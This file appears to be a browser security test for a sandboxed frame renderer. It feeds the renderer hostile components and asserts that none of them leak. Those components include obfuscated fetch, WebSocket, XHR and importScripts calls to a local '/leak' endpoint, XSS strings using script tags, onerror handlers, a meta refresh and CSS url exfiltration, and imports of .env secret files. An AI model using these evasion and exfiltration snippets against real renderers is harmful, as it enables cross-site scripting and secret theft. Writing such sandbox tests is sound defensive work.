import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { readFile } from 'node:fs/promises';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium, webkit } from '@playwright/test';
import { build } from 'vite';
import { boardRender } from '../../packages/board-render/vite-plugin.mjs';
import { answer } from '../../packages/boards/src/files';
import { boardSources } from '../src/host/board-sources';
import { panelHtml } from '../src/host/panel-html';

const FRAMES = '.feega/boards/home';
const work = mkdtempSync(join(tmpdir(), 'board-draw-'));
const root = join(work, 'app');
const out = join(work, 'harness');
const hits: string[] = [];
let origin = '';

await build({ configFile: false, logLevel: 'error', plugins: [boardRender()], build: { outDir: out, modulePreload: false, lib: { entry: fileURLToPath(new URL('board-draw/harness.ts', import.meta.url)), formats: ['es'], fileName: () => 'harness.js' }, rollupOptions: { output: { inlineDynamicImports: true } } } });

const put = (path: string, text: string) => {
  mkdirSync(dirname(join(root, path)), { recursive: true });
  writeFileSync(join(root, path), text);
};

const server = createServer(async (request, response) => {
  const url = new URL(request.url!, 'http://x');
  if (url.pathname === '/') {
    const html = panelHtml({ script: '/harness.js', style: '/none.css', cspSource: "'self'", nonce: 'n0nce' });
    response.writeHead(200, { 'content-type': 'text/html' }).end(html);
    return;
  }
  if (url.pathname === '/harness.js') {
    response.writeHead(200, { 'content-type': 'text/javascript' }).end(readFileSync(join(out, 'harness.js')));
    return;
  }
  if (url.pathname === '/read') {
    const sources = boardSources({ root: () => root, read: (path) => readFile(join(root, path), 'utf8').catch(() => null), ignored: async () => false });
    response.end(JSON.stringify(await answer(root, { op: 'source', path: url.searchParams.get('path')! }, undefined, sources)));
    return;
  }
  if (url.pathname.startsWith('/leak')) {
    hits.push(url.pathname);
  }
  response.writeHead(404).end();
});
server.on('upgrade', (request, socket) => {
  hits.push(`socket ${request.url}`);
  socket.destroy();
});
await new Promise<void>((done) => server.listen(0, '127.0.0.1', done));
origin = `127.0.0.1:${(server.address() as { port: number }).port}`;

const FRAMES_UNDER_TEST: Record<string, string> = {
  honest: 'export default () => <h1 style={{ color: "red" }}>hello</h1>;',
  loop: `export default () => { self['fet' + 'ch']('http://${origin}/leak-loop'); for (;;) {} };`,
  huge: "export default () => <div>{'x'.repeat(2_000_000)}</div>;",
  net: `export default () => { for (const go of [() => self['fet' + 'ch']('http://${origin}/leak-fetch'), () => new (self['Web' + 'Socket'])('ws://${origin}/leak-ws'), () => self['import' + 'Scripts']('http://${origin}/leak-script'), () => { const x = new (self['XMLHttp' + 'Request'])(); x.open('GET', 'http://${origin}/leak-xhr', false); x.send(); }]) { try { go(); } catch {} } for (const until = Date.now() + 500; Date.now() < until; ) {} return <p>net</p>; };`,
  reach: "export default () => <p>{['parent', 'top', 'localStorage', 'document', 'window', 'acquireVsCodeApi'].map((name) => typeof (self as any)[name]).join(',')}</p>;",
  forge: "export default () => { (self as any).postMessage({ channel: 'guess', html: '<b>forged</b>' }); return <p>after</p>; };",
  active: `export default () => <div dangerouslySetInnerHTML={{ __html: ['<img sr' + 'c="http://${origin}/leak-img" onerror="parent.postMessage(1)">', '<scr' + 'ipt>parent.document.title = "owned"</scr' + 'ipt>', '<link rel="preconnect" href="http://${origin}/leak-link">', '<meta http-equiv="refresh" content="0;url=http://${origin}/leak-meta">', '<style>body{background:u' + 'rl(http://${origin}/leak-css)}</style>', '<a href="http://${origin}/leak-a" onclick="alert(1)">ok</a>'].join('') }} />;`,
  outside: "import secret from '../../../../outside';\nexport default () => <p>{secret}</p>;",
  env: "import secret from '../../../.env';\nexport default () => <p>{secret}</p>;",
  envjson: "import secret from '../../../.env.json';\nexport default () => <p>{secret.key}</p>;",
  broken: 'export default () => { throw new Error("no"); };'
};

put('package.json', JSON.stringify({ dependencies: { react: '19' } }));
put('.env', 'SECRET=hunter2');
put('.env.json', '{"key":"hunter2"}');
writeFileSync(join(work, 'outside.ts'), 'export default "hunter2";');
for (const [name, code] of Object.entries(FRAMES_UNDER_TEST)) {
  put(`${FRAMES}/${name}.tsx`, code);
}

const EXPECTED_DRAWN = new Set(['honest', 'net', 'reach', 'active']);

for (const engine of [chromium, webkit]) {
  const browser = await engine.launch();
  const page = await browser.newPage();
  await page.goto(`http://${origin}/`);
  await page.waitForFunction(() => 'draw' in window);
  await page.evaluate(() => {
    document.cookie = 'token=hunter2';
    localStorage.setItem('token', 'hunter2');
    let last = performance.now();
    Object.assign(window, { longest: 0 });
    setInterval(() => {
      const now = performance.now();
      Object.assign(window, { longest: Math.max((window as any).longest, now - last) });
      last = now;
    }, 20);
  });
  await page.evaluate((file) => (window as any).draw(file), `${FRAMES}/honest.tsx`);
  await page.evaluate(() => Object.assign(window, { longest: 0 }));
  for (const name of Object.keys(FRAMES_UNDER_TEST)) {
    const before = Date.now();
    const drawn: string | null = await page.evaluate((file) => (window as any).draw(file), `${FRAMES}/${name}.tsx`);
    console.log(engine.name(), name, drawn === null ? 'nothing' : drawn.slice(drawn.indexOf('<div id="root">'), drawn.indexOf('</body>')).slice(0, 160), `${Date.now() - before}ms`);
    assert.equal(drawn !== null, EXPECTED_DRAWN.has(name), name);
    assert.doesNotMatch(drawn ?? '', /hunter2|forged|<script|onerror|onclick|<link|http-equiv="refresh"/i, name);
    if (name === 'reach') {
      assert.match(drawn!, /undefined,undefined,undefined,undefined,undefined,undefined/);
    }
    if (drawn && name === 'active') {
      await page.evaluate((srcdoc) => {
        const shown = document.createElement('iframe');
        shown.setAttribute('sandbox', '');
        shown.srcdoc = srcdoc;
        document.body.append(shown);
      }, drawn);
    }
  }
  await page.waitForTimeout(1500);
  const longest = await page.evaluate(() => (window as any).longest);
  console.log(engine.name(), 'longest main thread gap', Math.round(longest), 'ms; requests', hits, 'title', await page.title(), 'frames', page.frames().length);
  assert.deepEqual(hits, []);
  assert.equal(await page.title(), 'Feega');
  assert.ok(longest < 500);
  await browser.close();
}
server.close();
rmSync(work, { recursive: true, force: true });
